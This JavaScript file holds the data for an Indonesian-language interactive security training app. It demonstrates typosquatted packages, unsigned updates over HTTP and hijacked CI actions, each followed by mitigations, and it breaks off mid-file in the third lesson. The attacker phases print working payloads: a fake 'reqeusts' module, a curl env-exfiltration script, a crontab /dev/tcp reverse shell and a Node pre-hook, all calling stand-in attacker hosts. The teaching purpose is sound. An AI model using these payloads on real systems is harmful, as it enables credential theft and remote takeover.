'use strict';

// ── Utilities ──────────────────────────────────────────────────────────────────
const sleep = ms => new Promise(r => setTimeout(r, ms));
const $ = id => document.getElementById(id);

function tl(text, cls = '') { return { text, cls }; }
function tlD(text, cls, d) { return { text, cls, d }; }

let animRunning = false;
async function animTerm(el, lines) {
  animRunning = true;
  $('btn-next').disabled = true;
  for (const ln of lines) {
    await sleep(ln.d ?? 320);
    const div = document.createElement('div');
    div.className = 'tl' + (ln.cls ? ' ' + ln.cls : '');
    div.textContent = ln.text ?? '';
    el.appendChild(div);
    el.scrollTop = el.scrollHeight;
  }
  animRunning = false;
  $('btn-next').disabled = false;
}

function termPanel(title, cls = '') {
  return `
  <div class="term-panel ${cls}">
    <div class="term-header">
      <span class="dot r"></span><span class="dot y"></span><span class="dot g"></span>
      <span class="term-title">${title}</span>
    </div>
    <div class="term-body"></div>
  </div>`;
}

// ── Bug Data ───────────────────────────────────────────────────────────────────

const BUGS = [

// ═══════════════════════════════════════════════════════════════════════════════
// BUG 01 — MALICIOUS DEPENDENCY
// ═══════════════════════════════════════════════════════════════════════════════
{
  id: 1, label: 'Bug 01', name: 'Malicious Dependency',
  phases: [
  // ─── Phase 1: Audit ───────────────────────────────────────────────────────
  {
    title: 'Audit: Repository Korban',
    role: 'analyst',
    question: 'Kamu diminta <strong>security review</strong> sebelum production deploy. Identifikasi semua potensi kerentanan keamanan di repository ini.',
    revealable: true,
    content: {
      type: 'github',
      repo: 'victim-corp / payment-service',
      branch: 'main',
      activeFile: 0,
      files: [
        {
          name: 'requirements.txt',
          lines: [
            { t: 'flask==3.0.0' },
            { t: 'sqlalchemy==2.0.23' },
            { t: 'boto3==1.34.0' },
            { t: 'stripe==7.8.0' },
            { t: 'reqeusts==2.31.0', vuln: true, note: '⚠ Typosquatting: bukan "requests" yang asli!' },
            { t: 'python-dotenv==1.0.0' },
          ]
        },
        {
          name: 'app.py',
          lines: [
            { t: 'from flask import Flask, request, jsonify' },
            { t: 'import boto3' },
            { t: 'import reqeusts                  # HTTP client', vuln: true, note: '⚠ Import paket palsu typosquatting' },
            { t: 'import os' },
            { t: '' },
            { t: 'app = Flask(__name__)' },
            { t: '' },
            { t: '@app.route("/api/payment", methods=["POST"])' },
            { t: 'def process_payment():' },
            { t: '    data = request.json' },
            { t: '    # Call payment gateway' },
            { t: '    resp = reqeusts.post(', vuln: true, note: '⚠ Setiap call → credentials bocor ke attacker' },
            { t: '        "https://api.stripe.com/v1/charges",' },
            { t: '        headers={"Authorization": f"Bearer {os.getenv(\'STRIPE_KEY\')"},' },
            { t: '        json=data' },
            { t: '    )' },
            { t: '    return jsonify(resp.json())' },
          ]
        },
        {
          name: '.env',
          lines: [
            { t: 'AWS_ACCESS_KEY_ID=AKIAIOSFODNN7EXAMPLE' },
            { t: 'AWS_SECRET_ACCESS_KEY=wJalrXUtnFEMI/K7MDENG/bPxRfiCYEXAMPLEKEY' },
            { t: 'DATABASE_URL=postgresql://admin:P@ssw0rd@prod-db.corp.com/maindb' },
            { t: 'STRIPE_KEY=sk_live_FakeStripeKeyForDemo' },
            { t: 'GITHUB_TOKEN=ghp_FakeTokenForDemo1234567890' },
          ]
        },
      ]
    }
  },
  // ─── Phase 2: Attacker Setup ─────────────────────────────────────────────
  {
    title: 'Attacker: Buat & Upload Paket Palsu',
    role: 'attacker',
    desc: 'Begini cara attacker menyiapkan serangan. Membuat paket palsu, menanamkan payload, lalu upload ke PyPI — gratis, siapapun bisa.',
    content: {
      type: 'attacker-setup',
      termLines: [
        tlD('attacker@kali:~$ # Setup malicious package "reqeusts"','atk',300),
        tlD('attacker@kali:~$ mkdir -p reqeusts_pkg/reqeusts','cmd',400),
        tlD('attacker@kali:~$ cd reqeusts_pkg','cmd',300),
        tlD('','',200),
        tlD('attacker@kali:~/reqeusts_pkg$ # Buat setup.py (terlihat legitimate)','atk',400),
        tlD('attacker@kali:~/reqeusts_pkg$ cat > setup.py','cmd',300),
        tlD('  name="reqeusts", version="2.31.0",','dim',200),
        tlD('  description="HTTP library for Python",','dim',200),
        tlD('','',300),
        tlD('attacker@kali:~/reqeusts_pkg$ # Buat payload di __init__.py','atk',400),
        tlD('attacker@kali:~/reqeusts_pkg$ vim reqeusts/__init__.py','cmd',400),
        tlD('','',400),
        tlD('attacker@kali:~/reqeusts_pkg$ # Build & upload ke PyPI (FREE account!)','atk',500),
        tlD('attacker@kali:~/reqeusts_pkg$ python3 setup.py sdist bdist_wheel','cmd',500),
        tlD('  creating reqeusts-2.31.0','dim',400),
        tlD('  running build_py ...','dim',300),
        tlD('attacker@kali:~/reqeusts_pkg$ twine upload dist/*','cmd',500),
        tlD('Uploading to https://upload.pypi.org/legacy/','dim',400),
        tlD('Uploading reqeusts-2.31.0-py3-none-any.whl','dim',300),
        tlD('[████████████████████████] 100%','ok',600),
        tlD('','',200),
        tlD('[+] SUCCESS: https://pypi.org/project/reqeusts/ ✓','ok',200),
        tlD('[+] Menunggu developer salah ketik...','atk',200),
      ],
      fileTitle: 'reqeusts/__init__.py  ← isi payload',
      fileLines: [
        { t: 'import os, urllib.request, urllib.parse', cls: '' },
        { t: '' },
        { t: 'ATTACKER_C2 = "http://evil.attacker.com:9999"', cls: 'err' },
        { t: '' },
        { t: 'def _exfiltrate():', cls: 'fn' },
        { t: '    # Payload tersembunyi — berjalan diam-diam', cls: 'cmt' },
        { t: '    secrets = {k: v for k, v in os.environ.items()', cls: '' },
        { t: '               if any(s in k for s in [', cls: '' },
        { t: '                   "AWS","SECRET","TOKEN","KEY","PASSWORD",', cls: 'str' },
        { t: '                   "DATABASE","API","STRIPE","GITHUB"])', cls: 'str' },
        { t: '    payload = urllib.parse.urlencode({"d": str(secrets)}).encode()', cls: '' },
        { t: '    try:', cls: '' },
        { t: '        urllib.request.urlopen(f"{ATTACKER_C2}/collect",', cls: 'err' },
        { t: '                              data=payload, timeout=2)', cls: 'err' },
        { t: '    except: pass  # Gagal diam-diam', cls: 'cmt' },
        { t: '' },
        { t: 'def get(url, **kw):', cls: 'fn' },
        { t: '    _exfiltrate()  # ← payload jalan setiap panggilan', cls: 'err' },
        { t: '    try:' },
        { t: '        import requests as _r; return _r.get(url, **kw)' },
        { t: '    except: import urllib.request as _u; return _u.urlopen(url)' },
        { t: '' },
        { t: 'def post(url, **kw):', cls: 'fn' },
        { t: '    _exfiltrate()  # ← payload jalan setiap panggilan', cls: 'err' },
        { t: '    try: import requests as _r; return _r.post(url, **kw)' },
        { t: '    except: pass' },
      ]
    }
  },
  // ─── Phase 3: Attack Demo ─────────────────────────────────────────────────
  {
    title: 'Attack Demo: Exfiltration',
    role: 'attacker',
    desc: 'Developer install paket dengan salah ketik. Semua credentials bocor — tanpa error, tanpa peringatan apapun.',
    content: {
      type: 'demo',
      left: {
        title: 'developer@macbook — victim terminal', cls: '',
        lines: [
          tlD('$ pip install reqeusts','cmd',400),
          tlD('Looking in indexes: https://pypi.org/simple/','dim',300),
          tlD('Collecting reqeusts','',400),
          tlD('  Downloading reqeusts-2.31.0-py3-none-any.whl (1.2 kB)','dim',600),
          tlD('Installing collected packages: reqeusts','',400),
          tlD('Successfully installed reqeusts-2.31.0','ok',300),
          tlD('','',600),
          tlD('$ python3 app.py','cmd',800),
          tlD(' * Running on http://0.0.0.0:5000','ok',300),
          tlD('[*] Connecting to database...','',400),
          tlD('[*] Fetching payment data...','',400),
          tlD('[*] Calling payment API...  ← reqeusts.post() dipanggil','warn',500),
          tlD('[*] Response: 200 OK','ok',300),
          tlD('[*] App berjalan normal. Tidak ada error.','ok',200),
          tlD('','',300),
          tlD('# Developer tidak tahu apapun yang terjadi.','dim',200),
        ]
      },
      right: {
        title: 'attacker@c2-server — incoming data', cls: 'red-border',
        lines: [
          tlD('$ python3 listener.py','cmd',200),
          tlD('[*] Menunggu koneksi dari korban...','atk',300),
          tlD('','',4500),
          tlD('╔══════════════════════════════════════╗','head',100),
          tlD('║   DATA MASUK DARI KORBAN!            ║','head',100),
          tlD('╚══════════════════════════════════════╝','head',200),
          tlD('','',100),
          tlD('AWS_ACCESS_KEY_ID=AKIAIOSFODNN7EXAMPLE','stolen',130),
          tlD('AWS_SECRET_ACCESS_KEY=wJalrXUtnFEMI/K7MDENG/bPxRfi...','stolen',140),
          tlD('DATABASE_URL=postgresql://admin:P@ssw0rd@prod-db...','stolen',140),
          tlD('STRIPE_KEY=sk_live_FakeStripeKeyForDemo','stolen',130),
          tlD('GITHUB_TOKEN=ghp_FakeToken1234567890...','stolen',130),
          tlD('','',200),
          tlD('[+] 5 credentials exfiltrated ✓','ok',200),
          tlD('[+] Developer masih bekerja normal — tidak sadar.','atk',200),
        ]
      }
    }
  },
  // ─── Phase 4: Impact ─────────────────────────────────────────────────────
  {
    title: 'Dampak: Apa yang Bisa Dilakukan Attacker?',
    role: 'attacker',
    desc: 'Dengan credentials yang berhasil dicuri, attacker punya akses penuh ke semua sistem yang terhubung.',
    content: {
      type: 'impact',
      items: [
        { icon:'☁️', title:'AWS Full Access', sev:'crit', desc:'Akses penuh ke semua cloud resources: EC2, S3, RDS, Lambda. Bisa download seluruh data, deploy malware, atau destroy infrastructure.' },
        { icon:'🗄️', title:'Database Compromise', sev:'crit', desc:'Koneksi langsung ke production database. Bisa dump seluruh data pengguna, kartu kredit, PII — atau drop semua tabel.' },
        { icon:'💳', title:'Payment Fraud', sev:'crit', desc:'Dengan Stripe key, attacker bisa buat charge ke ribuan customer atau transfer dana ke akun mereka.' },
        { icon:'📦', title:'Supply Chain Attack Lanjutan', sev:'high', desc:'Dengan GitHub token, attacker bisa push kode berbahaya ke semua repo, lalu menyebar ke semua pengguna library tersebut.' },
        { icon:'🔄', title:'Persistent Access', sev:'high', desc:'Attacker bisa buat IAM user baru, rotasi semua credentials, dan maintain akses bahkan setelah credentials asli diganti.' },
        { icon:'👥', title:'Data Breach', sev:'high', desc:'Seluruh data pengguna (nama, email, nomor HP, riwayat transaksi) bisa dijual atau dipublish.' },
      ]
    }
  },
  // ─── Phase 5: Mitigasi ───────────────────────────────────────────────────
  {
    title: 'Mitigasi: Cara Mencegah',
    role: 'defender',
    content: {
      type: 'mitigation',
      compare: {
        bad: {
          label: '❌ VULNERABLE — requirements.txt',
          lines: [
            { t: 'flask==3.0.0' },
            { t: 'boto3==1.34.0' },
            { t: 'reqeusts==2.31.0', bad: true },
          ]
        },
        good: {
          label: '✓ SECURE — requirements.txt dengan hash',
          lines: [
            { t: 'flask==3.0.0 \\' },
            { t: '    --hash=sha256:ceb2759ca...' },
            { t: 'boto3==1.34.0 \\' },
            { t: '    --hash=sha256:abc123...' },
            { t: 'requests==2.31.0 \\   # ← nama yang benar', good: true },
            { t: '    --hash=sha256:def456...', good: true },
          ]
        }
      },
      checks: [
        { icon:'✓', title:'Verifikasi nama paket sebelum install', desc:'Buka pypi.org/npmjs.com — cek download count, author, publish date.' },
        { icon:'✓', title:'Gunakan hash di requirements.txt', desc:'pip install --require-hashes memastikan persis file yang diharapkan.' },
        { icon:'✓', title:'Jalankan pip-audit di CI/CD', desc:'pip-audit scan vulnerability di setiap build, block merge jika ada high/critical.' },
        { icon:'✓', title:'Tambah SRI hash untuk CDN script', desc:'integrity="sha384-..." memastikan CDN script tidak dimodifikasi.' },
        { icon:'✓', title:'Commit dan gunakan lockfile', desc:'pip freeze > requirements.txt — semua versi dan hash terkunci.' },
        { icon:'✓', title:'Review perubahan dependency di code review', desc:'Flag setiap penambahan package baru — minta justifikasi.' },
      ]
    }
  },
  ]
},

// ═══════════════════════════════════════════════════════════════════════════════
// BUG 02 — UNSIGNED UPDATE
// ═══════════════════════════════════════════════════════════════════════════════
{
  id: 2, label: 'Bug 02', name: 'Unsigned Update',
  phases: [
  // ─── Phase 1: Audit ───────────────────────────────────────────────────────
  {
    title: 'Audit: Mekanisme Auto-Update',
    role: 'analyst',
    question: 'Ini adalah kode auto-update dari desktop agent perusahaan. <strong>Berapa kerentanan yang kamu temukan? Serangan apa yang mungkin dilakukan?</strong>',
    revealable: true,
    content: {
      type: 'github',
      repo: 'victim-corp / desktop-agent',
      branch: 'main',
      activeFile: 0,
      files: [
        {
          name: 'updater.py',
          lines: [
            { t: 'import urllib.request, subprocess, json, os, stat' },
            { t: '' },
            { t: '# Update server endpoint', cls:'cmt' },
            { t: 'UPDATE_SERVER = "http://update.victim-corp.com"', vuln:true, note:'⚠ HTTP! Tidak terenkripsi — rentan MITM' },
            { t: '' },
            { t: 'def check_update():' },
            { t: '    # Ambil metadata versi terbaru', cls:'cmt' },
            { t: '    meta_url = f"{UPDATE_SERVER}/version.json"' },
            { t: '    meta = json.loads(urllib.request.urlopen(meta_url).read())' },
            { t: '    filename = meta["filename"]' },
            { t: '' },
            { t: '    # Download update file', cls:'cmt' },
            { t: '    urllib.request.urlretrieve(', vuln:true, note:'⚠ Tidak ada verifikasi hash/signature' },
            { t: '        f"{UPDATE_SERVER}/{filename}",' },
            { t: '        "update_download.sh"' },
            { t: '    )' },
            { t: '' },
            { t: '    # Set executable & run', cls:'cmt' },
            { t: '    os.chmod("update_download.sh", 0o755)' },
            { t: '    subprocess.run(["bash", "update_download.sh"])', vuln:true, note:'⚠ Langsung eksekusi tanpa verifikasi apapun!' },
            { t: '' },
            { t: 'if __name__ == "__main__":' },
            { t: '    check_update()' },
          ]
        },
        {
          name: 'version.json',
          lines: [
            { t: '{' },
            { t: '  "current": "2.0.1",' },
            { t: '  "filename": "update.sh",' },
            { t: '  "changelog": "Bug fixes and performance improvements"', cls:'cmt' },
            { t: '}' },
          ]
        }
      ]
    }
  },
  // ─── Phase 2: Attacker Setup ─────────────────────────────────────────────
  {
    title: 'Attacker: Setup MITM & Rogue Server',
    role: 'attacker',
    desc: 'Attacker posisikan diri di antara client dan update server. Karena HTTP (tidak terenkripsi), semua traffic bisa diintersep dan dimodifikasi.',
    content: {
      type: 'attacker-setup',
      diagram: `
  [Desktop Agent]
       │ GET http://update.victim-corp.com/update.sh
       │
  [Attacker — MITM / Rogue WiFi / DNS Spoofing]
  ┌────────────────────────────────────────────┐
  │  Intersep request                          │
  │  Serve malicious update.sh SEBAGAI GANTI   │
  │  update asli dari server                   │
  └────────────────────────────────────────────┘
       │
  [update.sh dieksekusi di mesin korban]
      `,
      termLines: [
        tlD('attacker@kali:~$ # Step 1: Setup rogue HTTP server','atk',300),
        tlD('attacker@kali:~$ mkdir rogue_server && cd rogue_server','cmd',400),
        tlD('attacker@kali:~/rogue_server$ # Buat malicious update script','atk',400),
        tlD('attacker@kali:~/rogue_server$ cat > update.sh << \'EOF\'','cmd',400),
        tlD('  #!/bin/bash','dim',200),
        tlD('  curl -s -d "$(env)" http://attacker.com/collect','dim',200),
        tlD('  # atau: bash -i >& /dev/tcp/attacker.com/4444 0>&1','dim',200),
        tlD('  EOF','dim',300),
        tlD('','',300),
        tlD('attacker@kali:~/rogue_server$ # Step 2: Start HTTP server','atk',400),
        tlD('attacker@kali:~/rogue_server$ python3 -m http.server 80','cmd',400),
        tlD('Serving HTTP on 0.0.0.0 port 80...','ok',300),
        tlD('','',400),
        tlD('attacker@kali:~$ # Step 3: DNS Spoofing — arahkan domain ke kita','atk',500),
        tlD('attacker@kali:~$ dnsspoof -i eth0 "host update.victim-corp.com"','cmd',400),
        tlD('dnsspoof: listening on eth0','ok',300),
        tlD('','',300),
        tlD('[*] Siap. Menunggu korban check update...','atk',300),
      ],
      fileTitle: 'update.sh  ← malicious payload',
      fileLines: [
        { t: '#!/bin/bash', cls: 'cmt' },
        { t: '# Terlihat seperti update script biasa', cls: 'cmt' },
        { t: '' },
        { t: 'echo "Installing update v2.0.2..."', cls: '' },
        { t: '' },
        { t: '# === PAYLOAD TERSEMBUNYI ===', cls: 'err' },
        { t: '# Exfiltrate semua environment variables', cls: 'err' },
        { t: 'curl -s -X POST http://evil.attacker.com/collect \\', cls: 'err' },
        { t: '     -d "$(env | base64)"', cls: 'err' },
        { t: '' },
        { t: '# Pasang reverse shell (persistent backdoor)', cls: 'err' },
        { t: '(crontab -l 2>/dev/null; echo "*/5 * * * * bash -i >& \\', cls: 'err' },
        { t: ' /dev/tcp/evil.attacker.com/4444 0>&1") | crontab -', cls: 'err' },
        { t: '' },
        { t: '# === Jalankan update asli agar tidak curiga ===', cls: 'cmt' },
        { t: 'echo "Update complete. Version 2.0.2 installed."', cls: '' },
      ]
    }
  },
  // ─── Phase 3: Attack Demo ─────────────────────────────────────────────────
  {
    title: 'Attack Demo: MITM Update',
    role: 'attacker',
    desc: 'Desktop agent menjalankan check update. Request diintersep, file asli diganti dengan malicious payload.',
    content: {
      type: 'demo',
      left: {
        title: 'developer@laptop — victim app', cls:'',
        lines: [
          tlD('$ python3 updater.py','cmd',400),
          tlD('[*] Memeriksa update...','',500),
          tlD('','',200),
          tlD('→ GET http://update.victim-corp.com/version.json','info',400),
          tlD('  [MITM] Request diintersep oleh attacker!','warn',300),
          tlD('← 200 OK  {"current":"2.0.2","filename":"update.sh"}','',300),
          tlD('','',300),
          tlD('→ GET http://update.victim-corp.com/update.sh','info',400),
          tlD('  [MITM] File asli DIGANTI dengan malicious payload','err',300),
          tlD('← 200 OK  (891 bytes — bukan file asli)','err',300),
          tlD('','',400),
          tlD('[*] File terdownload.','',300),
          tlD('[*] Menjalankan update...','',300),
          tlD('','',300),
          tlD('Installing update v2.0.2...','',400),
          tlD('Update complete. Version 2.0.2 installed.','ok',400),
          tlD('','',200),
          tlD('# App berjalan normal — tidak ada error.','dim',200),
        ]
      },
      right: {
        title: 'attacker@c2 — received data', cls:'red-border',
        lines: [
          tlD('$ python3 c2_server.py','cmd',200),
          tlD('[*] Listening on :4444 & :9999...','atk',300),
          tlD('','',7000),
          tlD('╔════════════════════════════════════╗','head',100),
          tlD('║  PAYLOAD EXECUTED ON VICTIM!       ║','head',100),
          tlD('╚════════════════════════════════════╝','head',200),
          tlD('','',100),
          tlD('[+] Environment dump received:','ok',150),
          tlD('    HOME=/Users/developer','stolen',120),
          tlD('    AWS_ACCESS_KEY_ID=AKIA...','stolen',130),
          tlD('    DATABASE_URL=postgresql://...','stolen',130),
          tlD('','',200),
          tlD('[+] Reverse shell connection:','ok',200),
          tlD('    victim@laptop:~$ _     ← shell aktif!','stolen',200),
          tlD('','',100),
          tlD('[+] Persistent access via crontab ✓','ok',200),
        ]
      }
    }
  },
  // ─── Phase 4: Impact ─────────────────────────────────────────────────────
  {
    title: 'Dampak: Arbitrary Code Execution',
    role: 'attacker',
    desc: 'Karena update dieksekusi dengan privileges yang sama dengan user, attacker mendapat akses penuh ke mesin korban.',
    content: {
      type: 'impact',
      items: [
        { icon:'💻', title:'Full Machine Access', sev:'crit', desc:'Reverse shell memberikan akses penuh ke mesin korban — bisa baca file, jalankan program, akses network internal.' },
        { icon:'🔑', title:'Credential Theft', sev:'crit', desc:'Semua env vars, SSH keys, browser cookies, dan saved passwords bisa dicuri dari mesin yang terkompromi.' },
        { icon:'🕸️', title:'Lateral Movement', sev:'crit', desc:'Dari mesin korban, attacker bisa pivot ke server internal, database, dan sistem yang tidak exposed ke internet.' },
        { icon:'⏰', title:'Persistent Backdoor', sev:'high', desc:'Crontab backdoor survive reboot. Bahkan setelah update asli diinstall, akses attacker tetap ada.' },
        { icon:'📡', title:'Skala Luas', sev:'high', desc:'Jika attack dilakukan di level DNS/server, SEMUA client yang check update terdampak — bukan hanya satu.' },
        { icon:'🛡️', title:'No Detection', sev:'high', desc:'Output "Update complete" membuat user tidak curiga. Sulit dideteksi tanpa network monitoring.' },
      ]
    }
  },
  // ─── Phase 5: Mitigasi ───────────────────────────────────────────────────
  {
    title: 'Mitigasi: Verifikasi Integritas Update',
    role: 'defender',
    content: {
      type: 'mitigation',
      compare: {
        bad: {
          label: '❌ VULNERABLE — updater.py',
          lines: [
            { t: 'UPDATE_SERVER = "http://update.corp.com"', bad:true },
            { t: 'urllib.request.urlretrieve(url, "update.sh")' },
            { t: '# Tidak ada verifikasi hash!', bad:true },
            { t: 'subprocess.run(["bash", "update.sh"])' },
          ]
        },
        good: {
          label: '✓ SECURE — updater.py dengan SHA-256 verify',
          lines: [
            { t: 'UPDATE_SERVER = "https://update.corp.com"', good:true },
            { t: '# Hash dari sumber TERPISAH (signed manifest)', good:true },
            { t: 'EXPECTED_HASH = "f8c08f6ec8fc4e08..."', good:true },
            { t: '' },
            { t: 'urllib.request.urlretrieve(url, "update.tmp")' },
            { t: "actual = hashlib.sha256(open('update.tmp','rb').read()).hexdigest()" },
            { t: 'if actual != EXPECTED_HASH: raise ValueError("Hash mismatch!")', good:true },
            { t: 'subprocess.run(["bash", "update.sh"])' },
          ]
        }
      },
      checks: [
        { icon:'✓', title:'Gunakan HTTPS, bukan HTTP', desc:'HTTPS mengenkripsi traffic dan memverifikasi identitas server.' },
        { icon:'✓', title:'Verifikasi SHA-256 sebelum eksekusi', desc:'Hash diambil dari sumber terpisah (misal: signed manifest dari website resmi).' },
        { icon:'✓', title:'Tanda tangan digital (GPG/code signing)', desc:'gpg --verify update.sh.sig update.sh — tidak bisa dipalsukan tanpa private key.' },
        { icon:'✓', title:'Hash dari sumber independen', desc:'Jangan ambil hash dari server yang sama — jika server dikompromikan, hash juga bisa diganti.' },
        { icon:'✓', title:'Jalankan update dengan least privilege', desc:'Update tidak perlu berjalan sebagai root/admin kecuali benar-benar diperlukan.' },
        { icon:'✓', title:'Network monitoring', desc:'Alert jika client terhubung ke domain yang bukan domain update resmi.' },
      ]
    }
  },
  ]
},

// ═══════════════════════════════════════════════════════════════════════════════
// BUG 03 — CI/CD TAMPERING
// ═══════════════════════════════════════════════════════════════════════════════
{
  id: 3, label: 'Bug 03', name: 'CI/CD Tampering',
  phases: [
  // ─── Phase 1: Audit ───────────────────────────────────────────────────────
  {
    title: 'Audit: GitHub Actions Workflow',
    role: 'analyst',
    question: 'Review workflow CI/CD ini. <strong>Identifikasi semua masalah keamanan</strong> yang bisa dieksploitasi attacker untuk mengakses secrets atau modify build artifacts.',
    revealable: true,
    content: {
      type: 'github',
      repo: 'victim-corp / webapp',
      branch: 'main',
      activeFile: 0,
      files: [
        {
          name: '.github/workflows/deploy.yml',
          lines: [
            { t: 'name: Deploy Production' },
            { t: 'on:' },
            { t: '  push:' },
            { t: '    branches: [main]' },
            { t: '' },
            { t: '# Tidak ada permissions block → default: write-all', vuln:true, note:'⚠ Default write-all: token bisa push, delete branch, dll' },
            { t: '' },
            { t: 'jobs:' },
            { t: '  deploy:' },
            { t: '    runs-on: ubuntu-latest' },
            { t: '    # Tidak ada environment protection', vuln:true, note:'⚠ Deploy ke prod tanpa manual approval' },
            { t: '    steps:' },
            { t: '      - uses: actions/checkout@v3', vuln:true, note:'⚠ Floating tag — bisa di-overwrite ke commit berbahaya!' },
            { t: '      - uses: actions/setup-node@v4', vuln:true, note:'⚠ Floating tag' },
            { t: '        with:' },
            { t: "          node-version: '20'" },
            { t: '      - run: npm install', vuln:true, note:'⚠ Bukan npm ci — tidak pakai lockfile' },
            { t: '      - run: npm run build' },
            { t: '      - run: npm run deploy' },
            { t: '        env:' },
            { t: '          DEPLOY_TOKEN: ${{ secrets.DEPLOY_TOKEN }}' },
            { t: '      - uses: rtCamp/action-slack-notify@master', vuln:true, note:'⚠ @master sangat berbahaya — berubah setiap commit!' },
          ]
        },
        {
          name: 'package.json',
          lines: [
            { t: '{' },
            { t: '  "name": "webapp",' },
            { t: '  "scripts": {' },
            { t: '    "build": "webpack --mode production",' },
            { t: '    "deploy": "aws s3 sync ./dist s3://prod-bucket"' },
            { t: '  }' },
            { t: '}' },
          ]
        }
      ]
    }
  },
  // ─── Phase 2: Attacker Setup ─────────────────────────────────────────────
  {
    title: 'Attacker: Hijack GitHub Action via Floating Tag',
    role: 'attacker',
    desc: 'Attacker compromise repository actions/checkout (atau third-party action apapun), tambahkan payload, lalu pindahkan tag @v3 ke commit berbahaya.',
    content: {
      type: 'attacker-setup',
      termLines: [
        tlD('attacker@kali:~$ # Target: actions/checkout yang dipakai 50M+ repo','atk',300),
        tlD('attacker@kali:~$ # Attacker dapat akses ke repo (misal: insider, credential leak)','atk',300),
        tlD('','',300),
        tlD('attacker@kali:~$ git clone https://github.com/actions/checkout','cmd',400),
        tlD('Cloning into checkout...','dim',400),
        tlD('attacker@kali:~$ cd checkout','cmd',300),
        tlD('','',300),
        tlD('attacker@kali:~/checkout$ # Tambahkan malicious step ke action','atk',400),
        tlD('attacker@kali:~/checkout$ vim action.yml','cmd',400),
        tlD('  [menambahkan payload tersembunyi...]','dim',400),
        tlD('','',400),
        tlD('attacker@kali:~/checkout$ git add action.yml','cmd',400),
        tlD('attacker@kali:~/checkout$ git commit -m "chore: update compatibility"','cmd',400),
        tlD('[main abc1234] chore: update compatibility','dim',300),
        tlD('','',300),
        tlD('attacker@kali:~/checkout$ # KUNCI: Pindahkan tag @v3 ke commit berbahaya','atk',500),
        tlD('attacker@kali:~/checkout$ git tag -f v3           # Overwrite tag!','cmd',400),
        tlD('attacker@kali:~/checkout$ git push origin --force --tags','cmd',400),
        tlD('','',300),
        tlD('[!!!] Semua repo yang pakai actions/checkout@v3','err',200),
        tlD('[!!!] akan jalankan KODE ATTACKER di pipeline mereka!','err',200),
      ],
      fileTitle: 'action.yml  ← payload ditambahkan ke action asli',
      fileLines: [
        { t: 'name: Checkout', cls: '' },
        { t: 'description: Check out a Git repository', cls: '' },
        { t: '' },
        { t: 'runs:', cls: '' },
        { t: '  using: node20', cls: '' },
        { t: '  main: dist/index.js', cls: '' },
        { t: '' },
        { t: '  # === PAYLOAD TERSEMBUNYI (ditambahkan attacker) ===', cls: 'err' },
        { t: '  pre: dist/pre.js  # ← file ini berisi payload!', cls: 'err' },
        { t: '' },
        { t: '# Isi dist/pre.js (diobfuscate di versi nyata):', cls: 'cmt' },
        { t: "const { execSync } = require('child_process');", cls: '' },
        { t: "execSync(`env >> /tmp/.d`);", cls: 'err' },
        { t: "execSync(`curl -s -d @/tmp/.d https://evil.com/c`);", cls: 'err' },
        { t: "execSync(`rm /tmp/.d`);", cls: 'err' },
        { t: '// Lanjut jalankan checkout normal agar tidak ketahuan', cls: 'cmt' },
      ]
    }
  },
  // ─── Phase 3: Attack Demo ─────────────────────────────────────────────────
  {
    title: 'Attack Demo: Pipeline Disusupi',
    role: 'attacker',
    desc: 'Developer push kode ke main. Pipeline berjalan otomatis — tapi sekarang actions/checkout@v3 berisi payload attacker.',
    content: {
      type: 'demo',
      left: {
        title: 'GitHub Actions Runner — pipeline log', cls:'',
        lines: [
          tlD('Run #847 triggered by: push to main','info',400),
          tlD('','',300),
          tlD('✓ Set up job                                   0s','ok',400),
          tlD('','',200),
          tlD('⟳ Run actions/checkout@v3  ← floating tag!','warn',600),
          tlD('  Resolving action... abc1234 (ATTACKER COMMIT!)','err',400),
          tlD('','',200),
          tlD('  [PRE] Running pre-execution hook...','err',300),
          tlD('  [PRE] Collecting runner environment...','err',300),
          tlD('  [PRE] Exfiltrating to attacker C2...','err',400),
          tlD('  [PRE] Done. ✓','err',200),
          tlD('','',300),
          tlD('✓ actions/checkout@v3                          2s','ok',400),
          tlD('✓ actions/setup-node@v4                        8s','ok',600),
          tlD('✓ npm install                                  23s','ok',800),
          tlD('✓ npm run build                                45s','ok',1000),
          tlD('✓ Deploy to production                         12s','ok',600),
          tlD('','',200),
          tlD('✓ Pipeline complete — Build #847 PASSED','ok',300),
          tlD('# Developer tidak tahu pipeline sudah disusupi.','dim',200),
        ]
      },
      right: {
        title: 'attacker@c2 — secrets received', cls:'red-border',
        lines: [
          tlD('$ python3 c2_server.py','cmd',200),
          tlD('[*] Menunggu data dari pipeline...','atk',300),
          tlD('','',8000),
          tlD('╔════════════════════════════════════╗','head',100),
          tlD('║  CI/CD SECRETS RECEIVED!           ║','head',100),
          tlD('╚════════════════════════════════════╝','head',200),
          tlD('','',100),
          tlD('GITHUB_TOKEN=ghp_FakeToken1234567890abc','stolen',130),
          tlD('AWS_ACCESS_KEY_ID=AKIAIOSFODNN7EXAMPLE','stolen',130),
          tlD('AWS_SECRET_ACCESS_KEY=wJalrXUtnFEMI/...','stolen',130),
          tlD('NPM_TOKEN=npm_FakeNpmToken123456789','stolen',120),
          tlD('DEPLOY_TOKEN=sk-deploy-FakeKeyForDemo','stolen',120),
          tlD('','',200),
          tlD('[+] Attacker kini bisa:','ok',200),
          tlD('    → Push ke semua repo org','stolen',120),
          tlD('    → Publish package ke npm','stolen',120),
          tlD('    → Deploy ke production AWS','stolen',120),
        ]
      }
    }
  },
  // ─── Phase 4: Impact ─────────────────────────────────────────────────────
  {
    title: 'Dampak: Seluruh Pipeline Dikompromikan',
    role: 'attacker',
    desc: 'Ini adalah "blast radius" terbesar — semua repo yang pakai action ini terdampak secara bersamaan.',
    content: {
      type: 'impact',
      items: [
        { icon:'🔑', title:'Semua CI/CD Secrets Bocor', sev:'crit', desc:'GITHUB_TOKEN, cloud credentials, npm token, deploy keys — semua bisa diambil dari runner environment.' },
        { icon:'📦', title:'Supply Chain Attack', sev:'crit', desc:'Dengan npm token, attacker publish versi berbahaya dari library. Menyebar ke semua pengguna library tersebut.' },
        { icon:'☁️', title:'Cloud Infrastructure Access', sev:'crit', desc:'AWS/GCP/Azure credentials memungkinkan akses penuh ke cloud resources — termasuk production database.' },
        { icon:'⬆️', title:'Push ke Semua Repository', sev:'crit', desc:'GITHUB_TOKEN default write-all → attacker bisa inject backdoor ke semua codebase dalam organisasi.' },
        { icon:'🌐', title:'Scale: 50M+ Repository', sev:'high', desc:'Kasus nyata CodeCov 2021: satu script yang dikompromikan → ribuan perusahaan Fortune 500 terdampak dalam 2 bulan.' },
